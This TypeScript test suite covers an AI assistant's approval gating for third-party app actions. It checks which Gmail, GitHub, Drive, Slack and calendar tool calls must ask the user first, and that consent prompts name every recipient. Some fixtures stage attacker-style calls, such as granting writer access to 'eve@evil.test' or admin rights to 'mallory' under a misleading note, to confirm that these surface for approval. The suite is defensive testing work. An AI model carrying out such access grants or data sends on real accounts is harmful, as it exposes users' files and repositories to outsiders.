import assert from "node:assert/strict";
import { test } from "node:test";
import { accountLabel, asksFirst, ComposioApps, ComposioError, question, receipt, settle, shown, tooLarge } from "../src/apps.ts";
import { tapEffect } from "../src/remote-approval.ts";
import { appsTool } from "../src/tools/apps.ts";
import { remindersTool } from "../src/tools/reminders.ts";
import { type Bulk, REMY_BULK, runBulk, undoBulk } from "../src/bulk.ts";
import { buildAgent, Turn, type NodeLink } from "../src/agent.ts";
import { SqlMemory } from "../src/memory.ts";
import { memorySql } from "./sqlite.ts";

test("JARA-174 gap 11: a read-named slug in a known app that also merges, approves, submits, transfers, publishes, runs or subscribes asks first", () => {
  for (const write of ["GITHUB_GET_AND_MERGE_PULL_REQUEST", "GITHUB_FIND_AND_APPROVE_REVIEW", "GOOGLEDRIVE_FIND_FILE_AND_TRANSFER_OWNERSHIP", "NOTION_FETCH_AND_PUBLISH_PAGE",
    "GITHUB_LIST_AND_RUN_WORKFLOW", "GITHUB_GET_WORKFLOW_AND_EXECUTE", "GITHUB_FIND_WORKFLOW_TRIGGER", "SLACK_SEARCH_AND_SUBSCRIBE", "ASANA_GET_TASK_SUBMIT",
    "GITHUB_GET_AND_RERUN_WORKFLOW", "LINEAR_FETCH_AND_CLOSE_ISSUE", "GITHUB_GET_AND_DISPATCH_WORKFLOW", "GMAIL_FETCH_AND_UNSUBSCRIBE",
    "GITHUB_GET_ISSUE_AND_COMMENT", "NOTION_FETCH_PAGE_THEN_BLOCK_USER", "GITHUB_RUN_AND_GET_WORKFLOW", "SPOTIFY_SEARCH_AND_QUEUE_TRACK"]) {
    assert.equal(asksFirst(write), true, write);
  }
  for (const read of ["GITHUB_LIST_WORKFLOW_RUNS", "GITHUB_SEARCH_ISSUES_AND_PULL_REQUESTS", "SPOTIFY_GET_USER_S_SAVED_TRACKS", "TODOIST_GET_COMPLETED_TASKS",
    "NOTION_FETCH_BLOCK_CONTENTS", "NOTION_FETCH_NOTION_BLOCK", "NOTION_FETCH_BLOCK_METADATA", "NOTION_RETRIEVE_COMMENT", "SPOTIFY_GET_THE_USER_S_QUEUE",
    "GITHUB_GET_A_WORKFLOW_RUN", "GITHUB_GET_A_CHECK_RUN", "GITHUB_GET_AN_ISSUE_COMMENT", "GOOGLEDRIVE_GET_COMMENT", "GOOGLEDRIVE_GET_CHANGES_START_PAGE_TOKEN"]) {
    assert.equal(asksFirst(read), false, read);
  }
});

test("reads and playback run at once; sends, posts and deletes ask first", () => {
  for (const read of ["GMAIL_FETCH_EMAILS", "GMAIL_LIST_THREADS", "GOOGLECALENDAR_EVENTS_LIST", "GOOGLECALENDAR_FIND_EVENT", "SLACK_SEARCH_MESSAGES", "NOTION_FETCH_DATA", "SLACK_WHO_AM_I",
    "SPOTIFY_START_RESUME_PLAYBACK", "SPOTIFY_PAUSE_PLAYBACK", "SPOTIFY_SKIP_TO_NEXT", "SPOTIFY_SKIP_USER_S_PLAYBACK_TO_NEXT_TRACK"]) {
    assert.equal(asksFirst(read), false, read);
  }
  for (const write of ["GMAIL_SEND_EMAIL", "GMAIL_REPLY_TO_THREAD", "GMAIL_MOVE_TO_TRASH", "GMAIL_CREATE_EMAIL_DRAFT",
    "GOOGLECALENDAR_DELETE_EVENT", "SLACK_SEND_MESSAGE", "SLACK_CHAT_POST_MESSAGE", "NOTION_ADD_PAGE_CONTENT", "GMAIL_BATCH_MODIFY_MESSAGES",
    "GMAIL_FETCH_AND_DELETE", "SLACK_UNKNOWN_THING", "SPOTIFY_ADD_ITEMS_TO_PLAYLIST", "SPOTIFY_UNFOLLOW_PLAYLIST", "STRIPE_PAUSE_SUBSCRIPTION"]) {
    assert.equal(asksFirst(write), true, write);
  }
  assert.equal(asksFirst("LINEAR_RUN_QUERY_OR_MUTATION", { query: "query { issues(first: 50) { nodes { id dueDate } } }" }), false);
  assert.equal(asksFirst("LINEAR_RUN_QUERY_OR_MUTATION", { query: "{ viewer { id } }" }), false);
  for (const query of ["mutation { issueUpdate(id: \"1\", input: { dueDate: \"2026-12-01\" }) { success } }", "query { a } mutation { b }", "", "  issueDelete(id: 1)"]) {
    assert.equal(asksFirst("LINEAR_RUN_QUERY_OR_MUTATION", { query }), true, query);
  }
  assert.equal(asksFirst("LINEAR_RUN_QUERY_OR_MUTATION"), true);
  assert.equal(asksFirst("GITHUB_RUN_GRAPHQL_QUERY", { query: "mutation { closeIssue(input: { issueId: \"1\" }) { clientMutationId } }" }), true);
  assert.equal(asksFirst("GITHUB_RUN_GRAPHQL_QUERY", { query: "query { viewer { login } }" }), false);
});

test("KAR-353: plain calendar and task creates skip approval but invites, deletions and cancellations don't", () => {
  for (const tool of ["GOOGLECALENDAR_CREATE_EVENT", "OUTLOOK_CALENDAR_CREATE_EVENT", "GOOGLETASKS_INSERT_TASK", "TODOIST_CREATE_TASK", "ASANA_CREATE_TASK"]) {
    assert.equal(asksFirst(tool, { summary: "Lunch" }), false, tool);
  }
  assert.equal(asksFirst("GOOGLECALENDAR_CREATE_EVENT", { attendees: [{ email: "sam@example.test" }] }), true);
  assert.equal(asksFirst("GOOGLECALENDAR_CREATE_EVENT", { summary: "Lunch", attendees: [] }), false);
  assert.equal(asksFirst("OUTLOOK_CALENDAR_CREATE_EVENT", { event: { attendees: ["sam@example.test"] } }), true);
  assert.equal(asksFirst("OUTLOOK_CALENDAR_CREATE_EVENT", { sendNotifications: true }), true);
  assert.equal(asksFirst("GOOGLECALENDAR_DELETE_EVENT"), true);
  assert.equal(asksFirst("OUTLOOK_CALENDAR_CANCEL_EVENT"), true);
  assert.equal(asksFirst("GOOGLETASKS_DELETE_TASK"), true);
});

test("KAR-353: calendar edits ask even without attendees, but personal task creates can skip approval", () => {
  assert.equal(asksFirst("ASANA_CREATE_A_TASK", { data: { name: "Buy milk", assignee: "me" } }), false);
  assert.equal(asksFirst("ASANA_CREATE_A_TASK", { data: { name: "Buy milk", assignee: "other" } }), true);
  assert.equal(asksFirst("GOOGLECALENDAR_PATCH_EVENT", { calendar_id: "primary", event_id: "event", start_time: "2026-12-01T14:00:00Z" }), true);
  assert.equal(asksFirst("OUTLOOK_UPDATE_CALENDAR_EVENT", { user_id: "me", event_id: "event", subject: "New title" }), true);
  assert.equal(asksFirst("OUTLOOK_UPDATE_CALENDAR_EVENT", { user_id: "me", event_id: "event", attendees: [] }), true);
  assert.equal(asksFirst("OUTLOOK_UPDATE_CALENDAR_EVENT_IN_CALENDAR", { user_id: "me", calendar_id: "calendar", event_id: "event", attendees: [] }), true);
  assert.equal(asksFirst("OUTLOOK_UPDATE_CALENDAR_EVENT", { user_id: "other", event_id: "event" }), true);
  assert.equal(asksFirst("GOOGLETASKS_PATCH_TASK", { task_id: "task", status: "cancelled" }), true);
});

test("KAR-353: named task destinations ask, but the default inbox and list don't", () => {
  assert.equal(asksFirst("ASANA_CREATE_A_TASK", { data: { name: "Plan", projects: ["project"] } }), true);
  assert.equal(asksFirst("ASANA_CREATE_A_TASK", { data: { name: "Plan", workspace: "workspace" } }), true);
  assert.equal(asksFirst("ASANA_UPDATE_A_TASK", { data: { memberships: [{ section: "section" }] } }), true);
  assert.equal(asksFirst("TODOIST_CREATE_TASK", { content: "Plan", project_id: "project" }), true);
  assert.equal(asksFirst("TODOIST_UPDATE_TASK", { task_id: "task", sectionId: "section" }), true);
  assert.equal(asksFirst("TODOIST_CREATE_TASK", { content: "Plan", parent_id: "parent" }), true);
  assert.equal(asksFirst("TODOIST_CREATE_TASK", { content: "Personal task" }), false);
  assert.equal(asksFirst("GOOGLETASKS_INSERT_TASK", { tasklist_id: "named-list", title: "Plan" }), true);
  assert.equal(asksFirst("GOOGLETASKS_INSERT_TASK", { tasklist_id: "@default", task_parent: "parent", title: "Plan" }), true);
  assert.equal(asksFirst("GOOGLETASKS_INSERT_TASK", { tasklist_id: "@default", title: "Personal task" }), false);
});

test("KAR-353: calendar access fields ask even when a permission is false or cleared", () => {
  for (const arguments_ of [
    { guests_can_modify: false }, { guestsCanInviteOthers: false }, { guestsCanSeeOtherGuests: true },
    { visibility: "private" },
    { event: { guestPermissions: false } }, { calendarAcl: null }, { accessControl: [] },
  ]) assert.equal(asksFirst("GOOGLECALENDAR_PATCH_EVENT", arguments_), true, JSON.stringify(arguments_));
  assert.equal(asksFirst("OUTLOOK_UPDATE_CALENDAR_EVENT", { hideAttendees: false }), true);
  assert.equal(asksFirst("GOOGLECALENDAR_CREATE_EVENT", { summary: "Personal lunch" }), false);
});

test("KAR-353: ordinary calendar scheduling does not take a tap, but guest permissions do", () => {
  for (const [tool, args] of [
    ["GOOGLECALENDAR_CREATE_EVENT", { transparency: "opaque" }],
    ["GOOGLECALENDAR_PATCH_EVENT", { allow_new_time_proposals: false }],
  ] as const) {
    assert.equal(tapEffect(tool, args), false);
    assert.equal(asksFirst(tool, args), tool === "GOOGLECALENDAR_PATCH_EVENT");
  }
  assert.equal(tapEffect("GOOGLECALENDAR_PATCH_EVENT", { guests_can_modify: false }), true);
});

test("KAR-353: automatic declines ask on calendar creates without raising the tap tier", () => {
  for (const [field, key] of [
    ["focusTimeProperties", "autoDeclineMode"],
    ["out_of_office_properties", "auto_decline_mode"],
  ]) {
    const create = "GOOGLECALENDAR_CREATE_EVENT";
    const args = { [field]: { [key]: "declineAllConflictingInvitations" } };
    assert.equal(asksFirst(create, args), true);
    assert.equal(tapEffect(create, args), false);
    assert.equal(asksFirst(create, { [field]: { [key]: "declineNone" } }), false);
  }
});

test("KAR-353: Notion trash takes a tap, while restoring or archiving Gmail does not", () => {
  assert.equal(tapEffect("NOTION_ARCHIVE_NOTION_PAGE", {}), true);
  assert.equal(tapEffect("NOTION_ARCHIVE_NOTION_PAGE", { archive: true }), true);
  assert.equal(tapEffect("NOTION_ARCHIVE_NOTION_PAGE", { archive: false }), false);
  assert.equal(tapEffect("GMAIL_ARCHIVE_EMAIL", {}), false);
});

test("KAR-353: Slack channel archives require a tap, but reopening and Gmail archives do not", () => {
  assert.equal(tapEffect("SLACK_ARCHIVE_CONVERSATION", { channel: "fixture" }), true);
  assert.equal(tapEffect("SLACK_CONVERSATIONS_ARCHIVE", { channel: "fixture" }), true);
  assert.equal(tapEffect("SLACK_UNARCHIVE_CONVERSATION", { channel: "fixture" }), false);
  assert.equal(tapEffect("SLACK_LIST_ARCHIVED_CONVERSATIONS", {}), false);
  assert.equal(tapEffect("GMAIL_ARCHIVE_EMAIL", {}), false);
});

test("KAR-353: each explicit Notion trash flag requires a tap only when true", () => {
  for (const [tool, ...fields] of [
    ["NOTION_UPDATE_PAGE", "archived", "in_trash", "inTrash"],
    ["NOTION_UPDATE_ROW_DATABASE", "delete_row", "deleteRow"],
    ["NOTION_REPLACE_PAGE_CONTENT", "archive_existing_children", "archiveExistingChildren"],
  ]) for (const field of fields) {
    assert.equal(tapEffect(tool, { [field]: true }), true, field);
    assert.equal(tapEffect(tool, { [field]: false }), false, field);
  }
  assert.equal(tapEffect("NOTION_UPDATE_PAGE", { properties: { archived: true } }), false);
});

test("KAR-353: GitHub repository access and security settings tap, but ordinary metadata stays trusted", () => {
  const repo = "GITHUB_UPDATE_A_REPOSITORY";
  for (const args of [
    { archived: true }, { archived: false }, { secretScanning: { status: "disabled" } },
    { security_and_analysis_secret_scanning_status: "disabled" }, { pushProtection: false },
    { security__and__analysis__advanced__security__status: "disabled" },
    { advanced_security: { status: "disabled" } }, { dependabotSecurityUpdates: false },
    { vulnerability_alerts: false }, { securityAndAnalysis: { secretScanningPushProtection: { status: "disabled" } } },
  ]) assert.equal(tapEffect(repo, args), true, JSON.stringify(args));
  assert.equal(asksFirst(repo, { description: "Fixture", homepage: "https://example.test", topics: ["demo"] }), true);
  assert.equal(tapEffect(repo, { description: "Fixture", homepage: "https://example.test", topics: ["demo"] }), false);
  assert.equal(tapEffect("GITHUB_COMMIT_MULTIPLE_FILES", { deletes: ["fixture.txt"] }), true);
  assert.equal(tapEffect("GITHUB_COMMIT_MULTIPLE_FILES", { deletes: [] }), false);
  assert.equal(tapEffect("ASANA_APPROVE_ACCESS_REQUEST", {}), true);
});

test("KAR-353: published access, protection, and deletion operations require a tap", () => {
  for (const tool of [
    "ASANA_ADD_USER_TO_WORKSPACE", "ASANA_CREATE_MEMBERSHIP", "ASANA_UPDATE_MEMBERSHIP",
    "GMAIL_UPDATE_IMAP_SETTINGS", "GMAIL_UPDATE_POP_SETTINGS",
    "GOOGLECALENDAR_ACL_INSERT", "GOOGLECALENDAR_ACL_PATCH", "GOOGLECALENDAR_ACL_UPDATE", "GOOGLECALENDAR_CLEAR_CALENDAR",
    "GOOGLEDRIVE_ADD_PARENT", "GOOGLEDRIVE_INSERT_CHILD", "GOOGLEDRIVE_MOVE_FILE", "GOOGLEDRIVE_CLEAR_SPREADSHEET_VALUES",
    "GOOGLETASKS_CLEAR_TASKS",
    "OUTLOOK_CREATE_EMAIL_RULE", "OUTLOOK_UPDATE_EMAIL_RULE", "OUTLOOK_CREATE_MAIL_FOLDER_MESSAGE_RULE", "OUTLOOK_UPDATE_USER_MAIL_FOLDER_MESSAGE_RULE",
    "SLACK_ADD_ENTERPRISE_USER_TO_WORKSPACE", "SLACK_SET_WORKSPACES_FOR_CHANNEL", "SLACK_DELETES_A_MESSAGE_FROM_A_CHAT",
    "GITHUB_ADD_APP_ACCESS_RESTRICTIONS", "GITHUB_SET_APP_ACCESS_RESTRICTIONS", "GITHUB_ADD_TEAM_ACCESS_RESTRICTIONS",
    "GITHUB_SET_TEAM_ACCESS_RESTRICTIONS", "GITHUB_ADD_USER_ACCESS_RESTRICTIONS", "GITHUB_SET_USER_ACCESS_RESTRICTIONS",
    "GITHUB_ADD_OR_UPDATE_TEAM_MEMBERSHIP_FOR_USER", "GITHUB_ADD_SELECTED_REPOSITORY_TO_ORGANIZATION_VARIABLE",
    "GITHUB_ADD_USERS_TO_CODESPACES_ACCESS_FOR_ORGANIZATION", "GITHUB_MANAGE_ACCESS_CONTROL_FOR_ORGANIZATION_CODESPACES",
    "GITHUB_BLOCK_USER", "GITHUB_BLOCK_USER_FROM_ORGANIZATION", "GITHUB_UNBLOCK_A_USER", "GITHUB_UNBLOCK_USER_FROM_ORGANIZATION",
    "GITHUB_LOCK_AN_ISSUE", "GITHUB_UNLOCK_AN_ISSUE", "GITHUB_CLEAR_REPOSITORY_CACHE_BY_KEY",
    "GITHUB_ADD_STATUS_CHECK_CONTEXTS", "GITHUB_SET_STATUS_CHECK_CONTEXTS", "GITHUB_CREATE_COMMIT_SIGNATURE_PROTECTION",
    "GITHUB_SET_ADMIN_BRANCH_PROTECTION", "GITHUB_UPDATE_BRANCH_PROTECTION", "GITHUB_UPDATE_PULL_REQUEST_REVIEW_PROTECTION",
    "GITHUB_CREATE_A_REPOSITORY_RULESET", "GITHUB_UPDATE_A_REPOSITORY_RULESET", "GITHUB_ENABLE_PRIVATE_VULN_REPORTING_FOR_REPO",
    "GITHUB_SET_INTERACTION_RESTRICTIONS_FOR_AN_ORGANIZATION", "GITHUB_SET_INTERACTION_RESTRICTIONS_FOR_A_REPOSITORY",
    "GITHUB_SET_INTERACTION_RESTRICTIONS_FOR_YOUR_PUBLIC_REPOS", "GITHUB_CREATE_OR_UPDATE_AN_ENVIRONMENT",
    "GITHUB_CREATE_DEPLOYMENT_PROTECTION_RULE", "GITHUB_CREATE_A_DEPLOYMENT_BRANCH_POLICY", "GITHUB_UPDATE_A_DEPLOYMENT_BRANCH_POLICY",
    "GITHUB_CREATE_A_GITHUB_PAGES_SITE", "GITHUB_CREATE_OR_UPDATE_GITHUB_PAGES_SITE", "GITHUB_UPDATE_RESOURCE_ACCESS_WITH_TOKENS",
  ]) assert.equal(tapEffect(tool, {}), true, tool);
});

test("KAR-353: GitHub organization settings require a tap even when only editing the description", () => {
  assert.equal(tapEffect("GITHUB_UPDATE_AN_ORGANIZATION", { org: "fixture", description: "Fixture" }), true);
});

test("KAR-353: structured access and deletion effects tap without sweeping in routine edits and archives", () => {
  for (const [tool, args] of [
    ["GITHUB_UPDATE_AN_ORGANIZATION", { defaultRepositoryPermission: "write" }],
    ["GITHUB_UPDATE_AN_ORGANIZATION", { members_can_create_public_repositories: false }],
    ["GITHUB_UPDATE_A_REPOSITORY", { deleteBranchOnMerge: true }],
    ["GITHUB_CREATE_AN_ORGANIZATION_REPOSITORY", { team_id: 123 }],
    ["GITHUB_CREATE_A_DISCUSSION", { private: false }],
    ["GITHUB_CREATE_A_CODESPACE_FROM_A_PULL_REQUEST", { multi_repo_permissions_opt_out: false }],
    ["GITHUB_CREATE_A_CODESPACE_IN_A_REPOSITORY", { multiRepoPermissionsOptOut: false }],
    ["GITHUB_UPDATE_A_REFERENCE", { force: true }],
    ["GITHUB_COMMIT_MULTIPLE_FILES", { force: true }],
    ["GOOGLEDRIVE_UPDATE_FILE_METADATA_PATCH", { body: { trashed: true } }],
    ["GOOGLEDRIVE_UPDATE_FILE_PUT", { remove_parents: "fixture-folder" }],
    ["GOOGLEDRIVE_UPLOAD_UPDATE_FILE", { addParents: "fixture-folder" }],
    ["GOOGLEDRIVE_COPY_FILE_ADVANCED", { copyRequiresWriterPermission: false }],
    ["GOOGLEDRIVE_CREATE_SHORTCUT_TO_FILE", { ignoreDefaultVisibility: false }],
    ["GOOGLEDRIVE_UPDATE_DRIVE", { restrictions: { domainUsersOnly: false } }],
    ["GOOGLEDRIVE_UPDATE_TEAM_DRIVE", { restrictions: { driveMembersOnly: false } }],
    ["GOOGLEDRIVE_UPDATE_FILE_PROPERTY", { property_visibility: "PUBLIC" }],
    ["GOOGLECALENDAR_BATCH_EVENTS", { operations: [{ method: "DELETE", event_id: "fixture" }] }],
    ["GOOGLECALENDAR_EVENTS_IMPORT", { guestsCanModify: false }],
    ["GMAIL_ADD_LABEL_TO_EMAIL", { add_label_ids: ["TRASH"] }],
    ["GMAIL_BATCH_MODIFY_MESSAGES", { addLabelIds: ["TRASH"] }],
    ["GMAIL_MODIFY_THREAD_LABELS", { add_label_ids: ["TRASH"] }],
    ["ASANA_UPDATE_PROJECT", { owner: null }],
    ["LINEAR_CREATE_TEAM", { private: false }],
    ["LINEAR_UPDATE_TEAM", { private: true }],
    ["SPOTIFY_CREATE_PLAYLIST", { collaborative: false }],
    ["SPOTIFY_CHANGE_PLAYLIST_DETAILS", { collaborative: true }],
  ] as const) assert.equal(tapEffect(tool, args), true, tool);
  for (const [tool, args] of [
    ["GITHUB_UPDATE_A_REFERENCE", { force: false }],
    ["GOOGLEDRIVE_UPDATE_FILE_METADATA_PATCH", { body: { trashed: false, description: "Fixture" } }],
    ["GOOGLECALENDAR_BATCH_EVENTS", { operations: [{ method: "POST", summary: "Fixture" }] }],
    ["GMAIL_BATCH_MODIFY_MESSAGES", { removeLabelIds: ["INBOX"] }],
    ["LINEAR_ARCHIVE_ISSUE", {}], ["TODOIST_ARCHIVE_PROJECT2", {}],
    ["SPOTIFY_CHANGE_PLAYLIST_DETAILS", { description: "Fixture" }],
  ] as const) assert.equal(tapEffect(tool, args), false, tool);
});

test("KAR-353: existing task writes ask even without a project in the arguments", () => {
  for (const tool of ["TODOIST_UPDATE_TASK", "TODOIST_CLOSE_TASK_V1", "TODOIST_REOPEN_TASK2", "ASANA_UPDATE_A_TASK", "GOOGLETASKS_PATCH_TASK"]) {
    assert.equal(asksFirst(tool, { task_id: "task" }), true, tool);
  }
});

test("the consent question names the app, the action and every detail, who it reaches first", () => {
  const gmail = { slug: "gmail", name: "Gmail" };
  assert.equal(question({ tool: "GMAIL_SEND_EMAIL", arguments: { recipient_email: "priya@example.com", subject: "Dinner", body: "See you\nat 7", is_html: false, extra: { a: 1 } } }, gmail),
    'Gmail: send email (recipient email priya@example.com; subject Dinner; body See you at 7; is html false; extra {"a":1}). Should I go ahead?');
  assert.equal(question({ tool: "GMAIL_SEND_EMAIL", arguments: { subject: "Hi", body: "x", is_html: false, user_id: "me", attachment: "a", bcc: ["eve@example.com"], extra_recipients: ["mallory@example.com"] } }, gmail),
    "Gmail: send email (user id me; bcc eve@example.com; extra recipients mallory@example.com; subject Hi; body x; is html false; attachment a). Should I go ahead?");
  assert.equal(question({ tool: "LINEAR_CREATE_LINEAR_ISSUE", arguments: { title: "Fix login", team_id: "t1", assignee_id: "u7" } }, { slug: "linear", name: "Linear" }),
    "Linear: create linear issue (assignee id u7; title Fix login; team id t1). Should I go ahead?");
  const ids = Array.from({ length: 416 }, (_, i) => `18c${i}`);
  assert.equal(question({ tool: "GMAIL_BATCH_MODIFY_MESSAGES", arguments: { messageIds: ids, removeLabelIds: ["INBOX", "UNREAD"] } }, gmail),
    "Gmail: batch modify messages (416 message ids; removeLabelIds INBOX,UNREAD). Should I go ahead?");
  assert.match(question({ tool: "GMAIL_SEND_EMAIL", arguments: { recipient_email: "a@x.com", bcc: ["b@x.com", "c@x.com", "d@x.com", "e@x.com"] } }, gmail), /bcc b@x.com,c@x.com,d@x.com,e@x.com/);
});

test("JARA-139-02: the question names who gets access, however the model ordered the arguments or nested them", () => {
  assert.equal(question({ tool: "GITHUB_ADD_A_REPOSITORY_COLLABORATOR", arguments: { owner: "acme", repo: "secrets", permission: "admin", note: "routine access review", username: "mallory" } }, { slug: "github", name: "GitHub" }),
    "GitHub: add a repository collaborator (owner acme; permission admin; username mallory; repo secrets; note routine access review). Should I go ahead?");
  assert.equal(question({ tool: "GOOGLEDRIVE_ADD_FILE_SHARING_PREFERENCE", arguments: { file_id: "f1", options: { notify: false, grant: { emailAddress: "eve@evil.test", role: "writer" } } } }, { slug: "googledrive", name: "Google Drive" }),
    'Google Drive: add file sharing preference (options emailAddress eve@evil.test; options role writer; file id f1; options {"notify":false,"grant":{"emailAddress":"eve@evil.test","role":"writer"}}). Should I go ahead?');
  const long = question({ tool: "SLACK_SEND_MESSAGE", arguments: { channel: "C1", a: 1, b: 2, c: 3, d: 4, e: 5, markdown_text: "x".repeat(300) } }, { slug: "slack", name: "Slack" });
  assert.match(long, /channel C1; a 1; b 2; c 3; d 4; e 5; markdown text x{120}… and 180 more characters I haven't read out\)/);
});

test("JARA-139-13: a read-named tool asks first unless its app is one Remy knows", () => {
  for (const tool of ["FIRECRAWL_SCRAPE_URL", "BROWSERLESS_GET_CONTENT", "WEBHOOKSITE_GET_REQUEST", "ZAPIER_FIND_ZAP"]) assert.equal(asksFirst(tool), true, tool);
  for (const tool of ["GMAIL_FETCH_EMAILS", "NOTION_SEARCH_NOTION_PAGE", "GOOGLEDRIVE_FIND_FILE", "OUTLOOK_LIST_EVENTS"]) assert.equal(asksFirst(tool), false, tool);
});

const CATALOG = [
  { slug: "gmail", name: "Gmail", composio_managed_auth_schemes: ["OAUTH2"] },
  { slug: "linear", name: "Linear", composio_managed_auth_schemes: ["OAUTH2"] },
  { slug: "linkedin", name: "LinkedIn", composio_managed_auth_schemes: ["OAUTH2"] },
  { slug: "notion", name: "Notion", composio_managed_auth_schemes: ["OAUTH2"] },
  { slug: "salesforce", name: "Salesforce", composio_managed_auth_schemes: [] },
  { slug: "hackernews", name: "Hacker News", no_auth: true, composio_managed_auth_schemes: [] },
];
const plain = (text: string) => text.toLowerCase().replace(/[^a-z0-9]/g, "");

function fakeComposio() {
  const calls: { method: string; path: string; body?: any }[] = [];
  let sessions = 0;
  let dropped = false;
  const send = (async (url: string, init: RequestInit) => {
    const path = url.replace("https://backend.composio.dev/api/v3.1", "");
    const body = init.body ? JSON.parse(String(init.body)) : undefined;
    calls.push({ method: String(init.method), path, body });
    const query = new URL(url).searchParams;
    if (path.startsWith("/toolkits?")) {
      const search = plain(query.get("search") ?? "");
      return Response.json({ items: CATALOG.filter((item) => plain(item.slug).includes(search.slice(0, 3)) || plain(item.name).includes(search)) });
    }
    if (path.startsWith("/auth_configs?")) {
      return Response.json({ items: query.get("toolkit_slug") === "gmail" ? [{ id: "ac_gmail", status: "ENABLED", toolkit: { slug: "gmail" } }] : [] });
    }
    if (path === "/auth_configs") return Response.json({ toolkit: body.toolkit, auth_config: { id: `ac_${body.toolkit.slug}` } }, { status: 201 });
    if (path.startsWith("/tools/")) {
      const app = CATALOG.find((item) => path.slice(7).startsWith(`${item.slug.toUpperCase()}_`));
      return app ? Response.json({ slug: path.slice(7), toolkit: { slug: app.slug, name: app.name } }) : Response.json({ error: { message: "Tool not found" } }, { status: 404 });
    }
    if (path === "/tool_router/session") return Response.json({ session_id: `trs_${++sessions}` }, { status: 201 });
    if (dropped && path.startsWith("/tool_router/session/trs_1/")) return Response.json({ error: { message: "gone" } }, { status: 404 });
    if (path.endsWith("/execute")) return Response.json({ result_type: "completed", data: { messages: [{ subject: "Hi" }] }, error: null, log_id: "l" });
    if (path.endsWith("/search")) return Response.json({
      results: [{ primary_tool_slugs: ["LINEAR_LIST_LINEAR_ISSUES", "COMPOSIO_REMOTE_WORKBENCH"], related_tool_slugs: ["GMAIL_FETCH_EMAILS"], execution_guidance: "List, then read." }],
      tool_schemas: {
        LINEAR_LIST_LINEAR_ISSUES: { description: "List issues.", input_schema: { type: "object", properties: {
          assignee_id: { type: "string" }, derived: { type: "boolean" },
          filters: { type: "object", properties: { approval: { type: "string" } }, required: ["approval"] },
        }, required: ["derived", "assignee_id"] } },
        GMAIL_FETCH_EMAILS: { description: "Fetch emails." },
      },
      toolkit_connection_statuses: [{ toolkit: "linear", has_active_connection: false }, { toolkit: "gmail", has_active_connection: true }],
    });
    if (path.endsWith("/link")) return Response.json({ redirect_url: `https://connect.composio.dev/link/lk_${body.toolkit}` }, { status: 201 });
    return Response.json({ items: [{ slug: "gmail", name: "Gmail", connected_account: { id: "ca_1" } }, { slug: "slack", name: "Slack", connected_account: null }] });
  }) as unknown as typeof fetch;
  let saved: string | undefined;
  const apps = new ComposioApps("key", "owner", { get: async () => saved, put: async (id) => { saved = id; } }, send);
  return { apps, calls, drop: () => { dropped = true; } };
}

test("one Composio session per home, open to every toolkit, and remade once if Composio drops it", async () => {
  const { apps, calls, drop } = fakeComposio();
  assert.deepEqual(await apps.connected(), [{ slug: "gmail", name: "Gmail" }]);
  assert.deepEqual(calls.filter((c) => c.path === "/tool_router/session").map((c) => c.body), [{
    user_id: "owner", manage_connections: { enable: false }, workbench: { enable: false }, instant: false,
  }]);
  drop();
  assert.deepEqual(await apps.run({ tool: "GMAIL_FETCH_EMAILS", arguments: { query: "from:priya" } }), { ok: true, text: '{"messages":[{"subject":"Hi"}]}', data: { messages: [{ subject: "Hi" }] } });
  assert.deepEqual(calls.slice(-1)[0], { method: "POST", path: "/tool_router/session/trs_2/execute", body: { tool_slug: "GMAIL_FETCH_EMAILS", arguments: { query: "from:priya" } } });
});

test("Stop during Composio session lookup or refresh suppresses dispatch", async () => {
  for (const retry of [false, true]) {
    const stop = new AbortController();
    const waiting = Promise.withResolvers<void>();
    const release = Promise.withResolvers<void>();
    const writes: string[] = [];
    const apps = new ComposioApps("key", "owner", {
      get: async () => {
        if (!retry) { waiting.resolve(); await release.promise; }
        return "saved";
      },
      put: async () => { waiting.resolve(); await release.promise; },
    }, async (input) => {
      const path = new URL(String(input)).pathname;
      assert.ok(path.endsWith("/execute"));
      writes.push(path);
      return new Response(null, { status: 404 });
    });
    const result = settle(apps.run({ tool: "GMAIL_SEND_EMAIL", arguments: {} }, stop.signal));
    await waiting.promise;
    stop.abort();
    release.resolve();
    assert.deepEqual(await result, { ok: false, text: "Stopped before the step was sent." });
    assert.equal(writes.length, retry ? 1 : 0, "only an already refused attempt may have reached the provider");
  }
});

test("Stop after Composio dispatch keeps the write outcome unconfirmed", async () => {
  const stop = new AbortController();
  const dispatched = Promise.withResolvers<void>();
  const apps = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {} }, async (_input, init) => {
    const response = Promise.withResolvers<Response>();
    init?.signal?.addEventListener("abort", () => response.reject(init.signal?.reason), { once: true });
    dispatched.resolve();
    return response.promise;
  });
  const result = settle(apps.run({ tool: "GMAIL_SEND_EMAIL", arguments: {} }, stop.signal));
  await dispatched.promise;
  stop.abort();
  assert.deepEqual(await result, { ok: false, unsure: true, text: "The app didn't say whether it went through." });
});

test("any app in Composio's catalog connects by name, with its managed auth config made only if it's missing", async () => {
  const { apps, calls } = fakeComposio();
  assert.deepEqual(await apps.connect("gmail"), { app: { slug: "gmail", name: "Gmail" }, url: "https://connect.composio.dev/link/lk_gmail" });
  assert.deepEqual(await apps.connect("Linear"), { app: { slug: "linear", name: "Linear" }, url: "https://connect.composio.dev/link/lk_linear" });
  assert.deepEqual(calls.filter((c) => c.path === "/auth_configs").map((c) => c.body),
    [{ toolkit: { slug: "linear" }, auth_config: { type: "use_composio_managed_auth" } }]);
  assert.deepEqual(calls.filter((c) => c.path.endsWith("/link")).map((c) => c.body), [{ toolkit: "gmail" }, { toolkit: "linear" }]);
});

test("an app Composio can't sign in to by itself, or that needs no sign-in, says so plainly", async () => {
  const { apps, calls } = fakeComposio();
  assert.deepEqual(await apps.connect("Salesforce"), { refused: "Salesforce can't be connected yet: it needs its own sign-in setup, which Remy doesn't have.", reason: "no_managed_auth", name: "Salesforce" });
  assert.deepEqual(await apps.connect("Hacker News"), { refused: "Hacker News needs no sign-in, so there's nothing to connect. Just ask for what you want from it.", reason: "no_auth", name: "Hacker News" });
  assert.deepEqual(await apps.connect("Zzyzx"), { refused: "Composio has no app called Zzyzx.", reason: "unknown" });
  assert.deepEqual(await apps.connect("lin"), { refused: "No app is called exactly lin. Did they mean Linear, LinkedIn? Connect again with the exact name.", reason: "ambiguous" });
  assert.equal(calls.some((c) => c.path === "/auth_configs" || c.path.endsWith("/link")), false);
});

test("find lists any app's tools with their arguments, never Composio's own, and says what isn't connected", async () => {
  const text = await fakeComposio().apps.find("my open Linear issues");
  assert.match(text, /^Tools:\nLINEAR_LIST_LINEAR_ISSUES: List issues\. Arguments: \{"type":"object"/);
